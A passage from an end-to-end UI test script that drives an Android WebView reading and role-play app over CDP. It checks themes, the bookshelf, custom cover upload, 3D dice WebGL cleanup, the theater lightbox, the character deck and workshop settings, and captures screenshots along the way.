        const backBtn = document.querySelector('[data-testid="settings-back"]');
        if (backBtn && backBtn.getClientRects().length) {
          backBtn.click();
          await sleep(160);
        }
        const paperQuickBtn = await waitFor(
          () => document.querySelector('[data-testid="settings-quick-realm-paper"]'),
          4000,
          'settings-quick-realm-paper',
        );
        paperQuickBtn.click();
        await waitFor(
          () => document.documentElement.getAttribute('data-theme') === 'paper',
          4000,
          'paper theme applied',
        );
        document.querySelector('[data-testid="settings-reading-craft"]')?.click();
        await waitFor(() => document.querySelector('[data-testid="switch-haptics"]'), 5000, 'feedback switches');
        await sleep(220);

        document.querySelector('[data-testid="btn-preview-foley"]')?.click();
        const hapticsBtn = document.querySelector('[data-testid="switch-haptics"]');
        const soundBtn = document.querySelector('[data-testid="switch-sound"]');
        const motionBtn = document.querySelector('[data-testid="switch-reduced-motion"]');
        motionBtn?.click();
        await sleep(120);
        const reducedAttr = document.documentElement.getAttribute('data-reduced-motion');
        motionBtn?.click();
        await sleep(160);
        return {
          haptics: hapticsBtn?.getAttribute('aria-checked'),
          sound: soundBtn?.getAttribute('aria-checked'),
          reducedAttr,
          theme: document.documentElement.getAttribute('data-theme'),
        };
      })()`);

      assert.equal(paperChecks.haptics, 'true', 'Haptics switch default should be true');
      assert.equal(paperChecks.sound, 'true', 'Foley sound switch default should be true');
      assert.equal(paperChecks.reducedAttr, 'true', 'Reduced motion switch did not set data-reduced-motion');
      assert.equal(paperChecks.theme, 'paper', 'Expected paper theme');

      captureAndroidScreen('21a-stage5a-paper-settings.png');

      await cdp.evalJs(`(async () => {
        document.querySelector('[data-testid="settings-back"]')?.click();
        await new Promise((r) => setTimeout(r, 160));
        document.querySelector('[data-testid="settings-quick-realm-ink-night"]')?.click();
        await new Promise((r) => setTimeout(r, 280));
      })()`);
      captureAndroidScreen('21b-stage5a-ink-settings.png');

      await cdp.evalJs(`(async () => {
        document.querySelector('[data-testid="settings-quick-realm-paper"]')?.click();
        await new Promise((r) => setTimeout(r, 160));
        document.querySelector('[data-testid="tab-bookshelf"]')?.click();
        await new Promise((r) => setTimeout(r, 340));
      })()`);
      captureAndroidScreen('21c-stage5a-paper-bookshelf.png');

      return `celestial=0, serif=NotoSerifSC, dockSlide=${Math.round(s5a.dockStartX)}->${Math.round(s5a.dockEndX)}, haptics+foley+reducedMotion=OK`;
    });

    // -----------------------------------------------------------------------
    // Case 22: Stage 5B Fine-Press Bookshelf, Hardcover Artwork, Custom Cover & Reader Refinements
    // -----------------------------------------------------------------------
    await runCase('22. Stage 5B: Fine-Press Hardcover, Un-nested Wall, Custom Cover & Refined Reader', async () => {
      // 1. Verify anti-template visual rules on bookshelf (paper & ink-night)
      const shelfCheck = await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        document.querySelector('[data-testid="tab-bookshelf"]')?.click();
        await sleep(300);
        const stitches = document.querySelectorAll('.ub-cover-stitches').length;
        const cartouche = document.querySelectorAll('.ub-cover-cartouche').length;
        const moon = document.querySelectorAll('.ub-armillary-moon').length;
        const oldStage = document.querySelectorAll('.ub-wall-cover-stage').length;
        const ribbonCount = document.querySelectorAll('[data-testid="book-reading-ribbon"]').length;
        const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
        const bodyText = document.body.textContent || '';
        const hasBannedCopy =
          bodyText.includes('案头正读') ||
          bodyText.includes('文字占位') ||
          bodyText.includes('继续展卷');
        return { stitches, cartouche, moon, oldStage, ribbonCount, noOverflow, hasBannedCopy };
      })()`);

      assert.equal(shelfCheck.stitches, 0, 'Cartoon notebook stitches must be removed');
      assert.equal(shelfCheck.cartouche, 0, 'White glyph cartouche sticker must be removed');
      assert.equal(shelfCheck.moon, 0, 'Floating moon must be removed from bookshelf');
      assert.equal(shelfCheck.oldStage, 0, 'Double-nested wall cover stage must be removed');
      assert.ok(shelfCheck.ribbonCount >= 1, 'Reading desk hardcover should show vermilion bookmark ribbon');
      assert.equal(shelfCheck.noOverflow, true, 'Android 12 bookshelf must have zero horizontal overflow');
      assert.equal(shelfCheck.hasBannedCopy, false, 'Banned legacy template labels still present on bookshelf');

      captureAndroidScreen('22a-stage5b-paper-bookshelf.png');

      // Switch to ink-night via compact header inkdrop button and capture
      await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        const btn = document.querySelector('[data-testid="btn-quick-theme-toggle"]');
        btn?.click();
        await sleep(160);
        btn?.click();
        await sleep(300);
      })()`);
      captureAndroidScreen('22b-stage5b-ink-bookshelf.png');

      // Switch back to paper, open Book Detail Sheet -> replace cover -> verify -> restore hardcover
      const detailResult = await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        const waitFor = async (fn, ms = 6000, label = 'cond') => {
          const end = Date.now() + ms;
          while (Date.now() < end) {
            const v = fn();
            if (v) return v;
            await sleep(50);
          }
          throw new Error('Timed out waiting for ' + label);
        };
        const btn = document.querySelector('[data-testid="btn-quick-theme-toggle"]');
        btn?.click();
        await sleep(260);

        const moreBtn = await waitFor(
          () => document.querySelector('[data-testid^="btn-book-more-"]'),
          5000,
          'book more button',
        );
        moreBtn.click();
        const detailMenu = await waitFor(
          () => document.querySelector('[data-testid="menu-book-details"]'),
          5000,
          'menu-book-details',
        );
        detailMenu.click();
        const sheet = await waitFor(
          () => document.querySelector('[data-testid="book-detail-sheet"]'),
          5000,
          'book-detail-sheet',
        );

        // Inject a genuinely valid solid-color PNG into input-book-cover via DataTransfer
        const b64 = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
        const bin = atob(b64);
        const bytes = new Uint8Array(bin.length);
        for (let i = 0; i < bin.length; i += 1) bytes[i] = bin.charCodeAt(i);
        const file = new File([bytes], 'custom-cover.png', { type: 'image/png' });
        const dt = new DataTransfer();
        dt.items.add(file);
        const input = sheet.querySelector('[data-testid="input-book-cover"]');
        input.files = dt.files;
        input.dispatchEvent(new Event('change', { bubbles: true }));

        await waitFor(
          () => (document.querySelector('[data-testid="book-cover-notice"]')?.textContent || '').includes('已更新自定义封面'),
          8000,
          'custom cover updated notice',
        );
        const imgEl = await waitFor(
          () => {
            const el = sheet.querySelector('[data-testid="book-cover-img"]');
            return el && el.complete && el.naturalWidth > 0 ? el : null;
          },
          6000,
          'decoded custom cover img',
        );
        const imgPresent = Boolean(imgEl && imgEl.naturalWidth > 0);
        return { imgPresent };
      })()`);
      assert.equal(detailResult.imgPresent, true, 'Custom cover image did not render in Book Detail Sheet');
      captureAndroidScreen('22c-stage5b-book-detail-cover.png');

      // Restore cover, close detail sheet, enter reader, verify TOC sliding pill & capture HUD
      const readerResult = await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        const waitFor = async (fn, ms = 6000, label = 'cond') => {
          const end = Date.now() + ms;
          while (Date.now() < end) {
            const v = fn();
            if (v) return v;
            await sleep(50);
          }
          throw new Error('Timed out waiting for ' + label);
        };
        document.querySelector('[data-testid="btn-restore-book-cover"]')?.click();
        await waitFor(
          () => (document.querySelector('[data-testid="book-cover-notice"]')?.textContent || '').includes('已恢复'),
          8000,
          'cover restored notice',
        );
        const closeBtn = Array.from(document.querySelectorAll('[data-testid="book-detail-sheet"] button')).find(
          (b) => b.textContent?.trim() === '关闭',
        );
        closeBtn?.click();
        await sleep(180);

        document.querySelector('[data-testid="btn-open-book"]')?.click();
        await waitFor(
          () => document.querySelector('[data-testid="book-reader-view"]'),
          6000,
          'reader opened',
        );
        await sleep(280);
        document.querySelector('[data-testid="btn-toggle-reader-hud"]')?.click();
        await sleep(320);
        const hudTopVisible = !document.querySelector('[data-testid="reader-hud-top"]')?.classList.contains('is-hidden');
        const hudBottomVisible = !document.querySelector('[data-testid="reader-hud-bottom"]')?.classList.contains('is-hidden');

        document.querySelector('[data-testid="btn-toggle-toc"]')?.click();
        const tocTabs = await waitFor(
          () => document.querySelector('.ub-toc-tabs[data-sliding-ready="true"]'),
          5000,
          'sliding TOC tabs',
        );
        const tocSliding = Boolean(tocTabs);
        const tocClose = Array.from(document.querySelectorAll('[data-testid="reader-toc"] button')).find(
          (b) => b.textContent?.trim() === '收起',
        );
        tocClose?.click();
        await sleep(180);
        document.querySelector('[data-testid="btn-toggle-reader-hud"]')?.click();
        await sleep(300);
        return { hudTopVisible, hudBottomVisible, tocSliding };
      })()`);

      assert.equal(readerResult.hudTopVisible, true, 'Reader HUD top not visible');
      assert.equal(readerResult.hudBottomVisible, true, 'Reader HUD bottom not visible');
      assert.equal(readerResult.tocSliding, true, 'TOC sliding indicator not ready');
      captureAndroidScreen('22d-stage5b-reader-hud.png');

      // Exit reader back to bookshelf so final state is clean
      await cdp.evalJs(`(async () => {
        document.querySelector('[aria-label="返回书架"]')?.click();
        await new Promise((r) => setTimeout(r, 280));
      })()`);

      return 'hardcover=OK, customCover+restore=OK, tocSlidingPill=OK, readerHud=OK';
    });

    // -----------------------------------------------------------------------
    // Case 23: Stage 5C Universal 3D Physical Fate Dice (WebGL 3D, GPU Cleanup & Reduced-Motion 2D Fallback)
    // -----------------------------------------------------------------------
    await runCase('23. Stage 5C: Universal 3D Physical Fate Dice, GPU Cleanup & Reduced-Motion 2D Fallback', async () => {
      // Navigate to Theater and ensure Fate Dice is enabled on the active session
      const paperRoll = await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        const waitFor = async (fn, ms = 10000, label = 'cond') => {
          const end = Date.now() + ms;
          while (Date.now() < end) {
            const v = fn();
            if (v) return v;
            await sleep(60);
          }
          throw new Error('Timed out waiting for ' + label);
        };

        document.querySelector('[data-testid="tab-theater"]')?.click();
        await sleep(320);

        // Make sure fate dice is enabled on current session (no dependency on window.__ubE2e after reloads)
        if (!document.querySelector('[data-testid="btn-open-fate-dice"]')) {
          const drawerBtn = await waitFor(
            () => document.querySelector('[data-testid="btn-open-theater-drawer"]'),
            6000,
            'btn-open-theater-drawer',
          );
          drawerBtn.click();
          const modeTab = await waitFor(
            () => document.querySelector('[data-testid="drawer-tab-mode"]'),
            6000,
            'drawer-tab-mode',
          );
          modeTab.click();
          await waitFor(
            () => document.querySelector('[data-testid="toggle-fate-dice"]'),
            6000,
            'toggle-fate-dice',
          );
          const pureToggle = document.querySelector('[data-testid="toggle-pure-tavern"] input[type="checkbox"]');
          if (pureToggle && pureToggle.checked) {
            pureToggle.click();
            await sleep(180);
          }
          const fateToggle = document.querySelector('[data-testid="toggle-fate-dice"] input[type="checkbox"]');
          if (fateToggle && !fateToggle.checked) {
            fateToggle.click();
            await sleep(200);
          }
          const closeBtn = document.querySelector('[data-testid="btn-close-sheet"]');
          closeBtn?.click();
          await sleep(240);
        }

        const idleActive = window.__ubDiceMetrics?.activeContexts ?? 0;
        const trigger = await waitFor(
          () => document.querySelector('[data-testid="btn-open-fate-dice"]'),
          6000,
          'btn-open-fate-dice',
        );
        trigger.click();

        const stage = await waitFor(
          () => document.querySelector('[data-testid="fate-dice-stage"]'),
          6000,
          'fate-dice-stage open',
        );
        await sleep(360);
        const rendererKind = stage.getAttribute('data-dice-renderer');
        const activeDuringOpen = window.__ubDiceMetrics?.activeContexts ?? 0;

        const rollBtn = await waitFor(
          () => document.querySelector('[data-testid="btn-dice-roll"]'),
          5000,
          'btn-dice-roll',
        );
        rollBtn.click();

        await waitFor(
          () => document.querySelector('[data-testid="fate-dice-stage"]')?.getAttribute('data-dice-phase') === 'settled',
          8000,
          '3D dice physics settle',
        );
        await sleep(320);
        const verdictText = document.querySelector('[data-testid="fate-dice-verdict"]')?.textContent?.trim() || '';
        const faceNum = Number(stage.getAttribute('data-dice-face') || '0');
        const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
        return { idleActive, rendererKind, activeDuringOpen, verdictText, faceNum, noOverflow };
      })()`);

      assert.equal(paperRoll.idleActive, 0, 'WebGL dice context must be 0 when idle');
      if (paperRoll.rendererKind === 'webgl-3d') {
        assert.equal(paperRoll.activeDuringOpen, 1, 'Expected 1 active WebGL context while 3D dice open');
      }
      assert.ok(paperRoll.verdictText.length >= 4, `Missing causal verdict text: ${paperRoll.verdictText}`);
      assert.ok(paperRoll.faceNum >= 1 && paperRoll.faceNum <= 12, `Invalid settled face: ${paperRoll.faceNum}`);
      assert.equal(paperRoll.noOverflow, true, '3D Fate Dice caused horizontal overflow');
      captureAndroidScreen('23a-stage5c-paper-dice-3d.png');

      // Close stage -> confirm WebGL context released to 0 -> switch to ink-night & roll again
      const inkRoll = await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        const waitFor = async (fn, ms = 10000, label = 'cond') => {
          const end = Date.now() + ms;
          while (Date.now() < end) {
            const v = fn();
            if (v) return v;
            await sleep(60);
          }
          throw new Error('Timed out waiting for ' + label);
        };

        document.querySelector('[data-testid="btn-dice-close"]')?.click();
        await waitFor(() => !document.querySelector('[data-testid="fate-dice-stage"]'), 5000, 'dice stage closed');
        await sleep(120);
        const afterCloseMetrics = window.__ubDiceMetrics ? { ...window.__ubDiceMetrics } : null;

        // Switch theme to ink-night
        document.querySelector('[data-testid="tab-settings"]')?.click();
        await sleep(220);
        if (!document.querySelector('[data-testid="btn-theme-ink"]')) {
          const appBtn = await waitFor(() => document.querySelector('[data-testid="settings-appearance"]'), 5000, 'settings-appearance');
          appBtn.click();
        }
        const inkBtn = await waitFor(() => document.querySelector('[data-testid="btn-theme-ink"]'), 5000, 'btn-theme-ink');
        inkBtn.click();
        await sleep(200);

        document.querySelector('[data-testid="tab-theater"]')?.click();
        await sleep(260);
        document.querySelector('[data-testid="btn-open-fate-dice"]')?.click();
        await waitFor(() => document.querySelector('[data-testid="fate-dice-stage"]'), 6000, 'ink dice open');
        await sleep(320);
        document.querySelector('[data-testid="btn-dice-roll"]')?.click();
        await waitFor(
          () => document.querySelector('[data-testid="fate-dice-stage"]')?.getAttribute('data-dice-phase') === 'settled',
          8000,
          'ink 3D dice settle',
        );
        await sleep(320);
        return { afterCloseMetrics };
      })()`);

      if (inkRoll.afterCloseMetrics) {
        assert.equal(inkRoll.afterCloseMetrics.activeContexts, 0, 'WebGL context leaked after closing 3D dice');
        assert.equal(
          inkRoll.afterCloseMetrics.totalDisposed,
          inkRoll.afterCloseMetrics.totalCreated,
          'Not all WebGL contexts were disposed',
        );
      }
      captureAndroidScreen('23b-stage5c-ink-dice-3d.png');

      // Close, enable reduced-motion -> verify 2D geometric seal fallback without creating new WebGL context -> restore defaults
      const reducedCheck = await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        const waitFor = async (fn, ms = 10000, label = 'cond') => {
          const end = Date.now() + ms;
          while (Date.now() < end) {
            const v = fn();
            if (v) return v;
            await sleep(60);
          }
          throw new Error('Timed out waiting for ' + label);
        };

        document.querySelector('[data-testid="btn-dice-close"]')?.click();
        await waitFor(() => !document.querySelector('[data-testid="fate-dice-stage"]'), 5000, 'ink dice closed');
        await sleep(120);
        const createdBefore = window.__ubDiceMetrics?.totalCreated ?? 0;

        document.querySelector('[data-testid="tab-settings"]')?.click();
        await sleep(200);
        if (!document.querySelector('[data-testid="switch-reduced-motion"]')) {
          const back = document.querySelector('[data-testid="settings-back"]');
          if (back && back.getClientRects().length) {
            back.click();
            await sleep(150);
          }
          const rcBtn = await waitFor(
            () => document.querySelector('[data-testid="settings-reading-craft"]'),
            5000,
            'settings-reading-craft',
          );
          rcBtn.click();
        }
        const rmToggle = await waitFor(
          () => document.querySelector('[data-testid="switch-reduced-motion"]'),
          5000,
          'switch-reduced-motion',
        );
        rmToggle.scrollIntoView({ block: 'center' });
        rmToggle.click();
        await sleep(180);

        document.querySelector('[data-testid="tab-theater"]')?.click();
        await sleep(220);
        document.querySelector('[data-testid="btn-open-fate-dice"]')?.click();
        const stage = await waitFor(() => document.querySelector('[data-testid="fate-dice-stage"]'), 5000, '2D fallback stage');
        const fallbackRenderer = stage.getAttribute('data-dice-renderer');
        const hasSvgFallback = Boolean(document.querySelector('[data-testid="fate-dice-2d-fallback"]'));
        document.querySelector('[data-testid="btn-dice-roll"]')?.click();
        await waitFor(
          () => document.querySelector('[data-testid="fate-dice-stage"]')?.getAttribute('data-dice-phase') === 'settled',
          4000,
          '2D instant settle',
        );
        document.querySelector('[data-testid="btn-dice-close"]')?.click();
        await waitFor(() => !document.querySelector('[data-testid="fate-dice-stage"]'), 4000, '2D stage closed');

        const createdAfter = window.__ubDiceMetrics?.totalCreated ?? 0;
        const activeFinal = window.__ubDiceMetrics?.activeContexts ?? 0;

        // Restore reduced-motion off and paper theme
        document.querySelector('[data-testid="tab-settings"]')?.click();
        await waitFor(
          () => document.querySelector('[data-testid="settings-quick-realm-paper"]'),
          5000,
          'settings-quick-realm-paper',
        );
        document.querySelector('[data-testid="settings-quick-realm-paper"]')?.click();
        await sleep(140);
        document.querySelector('[data-testid="settings-reading-craft"]')?.click();
        const rmRestore = await waitFor(
          () => document.querySelector('[data-testid="switch-reduced-motion"]'),
          5000,
          'switch-reduced-motion restore',
        );
        rmRestore.click();
        await sleep(180);

        return { fallbackRenderer, hasSvgFallback, createdBefore, createdAfter, activeFinal };
      })()`);

      assert.equal(reducedCheck.fallbackRenderer, '2d-fallback', 'Reduced motion did not switch to 2D fallback');
      assert.equal(reducedCheck.hasSvgFallback, true, '2D geometric SVG seal not rendered');
      assert.equal(reducedCheck.createdAfter, reducedCheck.createdBefore, 'Reduced motion must not allocate WebGL context');
      assert.equal(reducedCheck.activeFinal, 0, 'Final active WebGL context count must be 0');

      return `renderer=${paperRoll.rendererKind}, face=${paperRoll.faceNum}, gpuLeak=0, reducedMotion2D=OK`;
    });

    // -----------------------------------------------------------------------
    // CASE 24: Stage 5D — Editorial Theater, Frameless Cinema, Lightbox & 3D Deck
    // -----------------------------------------------------------------------
    await runCase(
      '24. Stage 5D: Editorial Theater, Frameless Mist Cinema, Lightbox & 3D Physical Deck',
      async () => {
        const stageAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-theater"]')?.click();
          const stage = await waitFor(() => document.querySelector('[data-testid="theater-stage"]'), 8000, 'theater-stage');
          await sleep(260);

          const setNativeSelect = (sel, val) => {
            const setter = Object.getOwnPropertyDescriptor(HTMLSelectElement.prototype, 'value')?.set;
            if (setter) setter.call(sel, val);
            else sel.value = val;
            sel.dispatchEvent(new Event('input', { bubbles: true }));
            sel.dispatchEvent(new Event('change', { bubbles: true }));
          };

          // Ensure we are on a session that has an inline cinema shot (and cast dossiers)
          if (!document.querySelector('[data-testid="btn-open-lightbox"]')) {
            document.querySelector('[data-testid="btn-open-branches"]')?.click();
            const sel0 = await waitFor(() => document.querySelector('[data-testid="select-session"]'), 5000, 'select-session');
            const ids = Array.from(sel0.options).map((o) => o.value).filter(Boolean);
            document.querySelector('[data-testid="btn-close-sheet"]')?.click();
            await sleep(160);
            for (const id of ids) {
              document.querySelector('[data-testid="btn-open-branches"]')?.click();
              const sel = await waitFor(() => document.querySelector('[data-testid="select-session"]'), 5000, 'select-session-loop');
              setNativeSelect(sel, id);
              await sleep(450);
              if (document.querySelector('[data-testid="btn-open-lightbox"]')) break;
            }
          }
          if (!document.querySelector('[data-testid="btn-open-lightbox"]')) {
            const directBtns = document.querySelectorAll('[data-testid="btn-direct-shot"]');
            const lastDirect = directBtns[directBtns.length - 1];
            if (lastDirect) {
              lastDirect.click();
              const shootBtn = await waitFor(() => document.querySelector('[data-testid="btn-shoot"]'), 6000, 'btn-shoot');
              shootBtn.click();
              await waitFor(() => document.querySelector('[data-testid="btn-open-lightbox"]'), 20000, 'fresh shot persisted');
            }
          }

          const moonCount = document.querySelectorAll('.ub-armillary-moon').length;
          const stageRect = stage.getBoundingClientRect();
          const readingRatio = stageRect.height / window.innerHeight;

          const stillBtn = await waitFor(() => document.querySelector('[data-testid="btn-open-lightbox"]'), 6000, 'btn-open-lightbox');
          stillBtn.scrollIntoView({ block: 'center' });
          await sleep(420);
          const stillStyle = getComputedStyle(stillBtn);
          const img = await waitFor(() => {
            const el = stillBtn.querySelector('img');
            return el && el.complete && el.naturalWidth > 1 ? el : null;
          }, 12000, 'inline cinema img decoded');
          const revealed = img.classList.contains('is-revealed');
          const hasExpandCorner = stillBtn.querySelector('.ub-cin-expand') !== null;
          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;

          return {
            moonCount,
            readingRatio,
            borderTop: stillStyle.borderTopWidth,
            revealed,
            hasExpandCorner,
            noOverflow,
          };
        })()`);

        assert.equal(stageAudit.moonCount, 0, 'Stage 5D must not render ArmillaryMoonMark on theater');
        assert.ok(stageAudit.readingRatio >= 0.5, `Reading viewport share too small: ${stageAudit.readingRatio}`);
        assert.equal(stageAudit.borderTop, '0px', 'Inline cinema still must be strictly frameless');
        assert.equal(stageAudit.revealed, true, 'Mist-focus reveal class missing on loaded still');
        assert.equal(stageAudit.hasExpandCorner, false, 'Corner zoom badge should not obscure inline still');
        assert.equal(stageAudit.noOverflow, true, 'Theater main stage caused horizontal overflow');
        captureAndroidScreen('24a-stage5d-paper-theater-cinema.png');

        // Lightbox check + screenshot
        const lightboxAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 8000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="btn-open-lightbox"]')?.click();
          const lb = await waitFor(() => document.querySelector('[data-testid="cinema-lightbox"]'), 6000, 'cinema-lightbox');
          await waitFor(() => lb.querySelector('img')?.naturalWidth > 1, 10000, 'lightbox img decoded');
          await sleep(220);
          const hasRetake = Boolean(document.querySelector('[data-testid="btn-lightbox-retake"]'));
          const zoomBtn = document.querySelector('[data-testid="btn-lightbox-zoom"]');
          zoomBtn?.click();
          await sleep(160);
          const zoomed = zoomBtn?.getAttribute('aria-pressed') === 'true';
          zoomBtn?.click();
          await sleep(140);
          return { hasRetake, zoomed };
        })()`);

        assert.equal(lightboxAudit.hasRetake, true, 'Lightbox should expose direct retake action');
        assert.equal(lightboxAudit.zoomed, true, 'Lightbox zoom toggle failed');
        captureAndroidScreen('24b-stage5d-lightbox.png');

        // 3D Physical Character Deck check + screenshot
        const deckAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 8000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="btn-close-lightbox"]')?.click();
          await waitFor(() => !document.querySelector('[data-testid="cinema-lightbox"]'), 5000, 'lightbox closed');
          await sleep(160);

          document.querySelector('[data-testid="btn-open-character-deck"]')?.click();
          await sleep(220);
          if (!document.querySelector('[data-testid="character-deck-overlay"]')) {
            // If pending people review intercepted deck entry, ignore pending item(s) then re-open deck
            for (let k = 0; k < 5; k += 1) {
              const ignoreBtn = Array.from(document.querySelectorAll('[data-testid="people-suggestion"] button'))
                .find((b) => b.textContent?.trim() === '忽略');
              if (!ignoreBtn) break;
              ignoreBtn.click();
              await sleep(260);
            }
            document.querySelector('[data-testid="btn-close-sheet"]')?.click();
            await sleep(180);
            document.querySelector('[data-testid="btn-open-character-deck"]')?.click();
          }
          const deck = await waitFor(() => document.querySelector('[data-testid="character-deck-overlay"]'), 6000, 'deck overlay');
          await sleep(320);
          const orbitCount = deck.querySelectorAll('.ub-hand-orbit').length;
          const flipper = await waitFor(() => document.querySelector('[data-testid="deck-focused-detail"]'), 5000, 'deck flipper');
          const transformStyle = getComputedStyle(flipper).transformStyle;

          document.querySelector('[data-testid="btn-deck-flip"]')?.click();
          await waitFor(() => flipper.getAttribute('data-flipped') === 'true', 5000, '3D card flipped');
          await sleep(520);
          const backVisible = Boolean(document.querySelector('[data-testid="deck-card-back"]'));
          const presenceBar = Boolean(document.querySelector('[data-testid="deck-presence-control"]'));
          return { orbitCount, transformStyle, backVisible, presenceBar };
        })()`);

        assert.equal(deckAudit.orbitCount, 0, 'Deck must not render legacy ub-hand-orbit rings');
        assert.equal(deckAudit.transformStyle, 'preserve-3d', '3D card flipper lost preserve-3d');
        assert.equal(deckAudit.backVisible, true, '3D card back dossier not visible');
        assert.equal(deckAudit.presenceBar, true, 'Presence control missing on 3D card back');
        captureAndroidScreen('24c-stage5d-deck-3d-back.png');

        // Close deck, switch to Ink-Night, capture ink-night theater with frameless dark still, then restore Paper
        await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 8000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="btn-close-deck"]')?.click();
          await waitFor(() => !document.querySelector('[data-testid="character-deck-overlay"]'), 5000, 'deck closed');
          await sleep(160);

          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(180);
          if (!document.querySelector('[data-testid="btn-theme-ink"]')) {
            document.querySelector('[data-testid="settings-appearance"]')?.click();
          }
          const inkBtn = await waitFor(() => document.querySelector('[data-testid="btn-theme-ink"]'), 5000, 'btn-theme-ink');
          inkBtn.click();
          await sleep(200);

          document.querySelector('[data-testid="tab-theater"]')?.click();
          const stillBtn = await waitFor(() => document.querySelector('[data-testid="btn-open-lightbox"]'), 6000, 'ink still');
          stillBtn.scrollIntoView({ block: 'center' });
          await sleep(320);
        })()`);
        captureAndroidScreen('24d-stage5d-ink-theater-cinema.png');

        await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(180);
          document.querySelector('[data-testid="btn-theme-paper"]')?.click();
          await sleep(180);
        })()`);

        return `frameless=OK, readingShare=${stageAudit.readingRatio.toFixed(2)}, lightboxRetake=OK, deck3d=preserve-3d`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 25: Stage 5E Tavern Workshop Six Modules & 9-Section Flagship Settings
    // -----------------------------------------------------------------------
    await runCase(
      '25. Stage 5E: Ex-Libris Workshop Gallery, Sliding Pills, 9-Section Settings Digest & Persistence',
      async () => {
        const workshopAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 8000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          // Ensure Paper theme first
          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(180);
          if (!document.querySelector('[data-testid="btn-theme-paper"]')) {
            document.querySelector('[data-testid="settings-appearance"]')?.click();
            await sleep(160);
          }
          document.querySelector('[data-testid="btn-theme-paper"]')?.click();
          await sleep(180);

          document.querySelector('[data-testid="tab-tavern"]')?.click();
          const listToggle = await waitFor(
            () => document.querySelector('[data-testid="workshop-view-list"]'),
            6000,
            'workshop-view-list',
          );
          if (listToggle.getAttribute('aria-pressed') !== 'true') {
            listToggle.click();
            await sleep(140);
          }
          const shelves = await waitFor(
            () => document.querySelector('.wk-shelves[data-sliding-ready="true"]'),
            6000,
            'sliding workshop shelves',
          );
          document.querySelector('[data-testid="workshop-card"]')?.click();
          await waitFor(
            () => document.querySelectorAll('[data-testid="tavern-card-item"]').length >= 1,
            6000,
            'workshop cards',
          );
          await sleep(260);
          const bookplates = document.querySelectorAll('[data-testid="card-bookplate"]').length;
          const legacyOrbs = document.querySelectorAll(
            '[data-testid="card-bookplate"] circle, [data-testid="card-bookplate"] ellipse',
          ).length;
          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          return { slidingReady: Boolean(shelves), bookplates, legacyOrbs, noOverflow };
        })()`);

        assert.equal(workshopAudit.slidingReady, true, 'Workshop sliding pill not ready on WebView 91');
        assert.ok(workshopAudit.bookplates >= 1, 'Expected at least 1 ex-libris bookplate in Workshop');
        assert.equal(workshopAudit.legacyOrbs, 0, 'Ex-libris bookplate must not contain legacy circles/ellipses');
        assert.equal(workshopAudit.noOverflow, true, 'Workshop mobile layout overflowed horizontally');
        captureAndroidScreen('25a-stage5e-paper-workshop.png');

        const settingsAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 8000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(220);
          const backBtn = document.querySelector('[data-testid="settings-back"]');
          if (backBtn && backBtn.getClientRects().length) {
            backBtn.click();
            await sleep(180);
          }
          const hourglass = await waitFor(
            () => document.querySelector('[data-testid="settings-reading-hourglass"]'),
            6000,
            'settings-reading-hourglass',
          );
          const fourIds = ['appearance', 'reading-craft', 'vault-archive', 'diagnostics'];
          const presentCount = fourIds.filter((id) =>
            Boolean(document.querySelector('[data-testid="settings-' + id + '"]')),
          ).length;
